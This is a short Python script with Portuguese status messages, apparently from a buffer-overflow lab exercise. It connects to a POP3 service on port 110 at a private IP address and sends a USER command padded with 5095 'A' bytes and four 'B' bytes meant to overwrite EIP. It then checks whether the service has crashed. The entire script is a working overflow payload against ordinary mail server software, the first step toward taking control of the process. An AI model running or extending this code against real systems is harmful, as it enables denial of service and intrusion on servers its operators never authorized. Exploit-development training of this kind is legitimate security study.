import socket
import time

target = "192.168.0.15"
port = 110

offset = b"A" * 5095
eip = b"B" * 4

payload = offset + eip

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect((target, port))

banner = s.recv(1024)
if not banner:
	print("[!] Sem banner. Serviço pode ter crashado.")

s.send(b"USER " + payload + b"\r\n")
response = s.recv(1024)

if not response:
	print("[!] Sem resposta no USER. Possível crash.")

s.close()

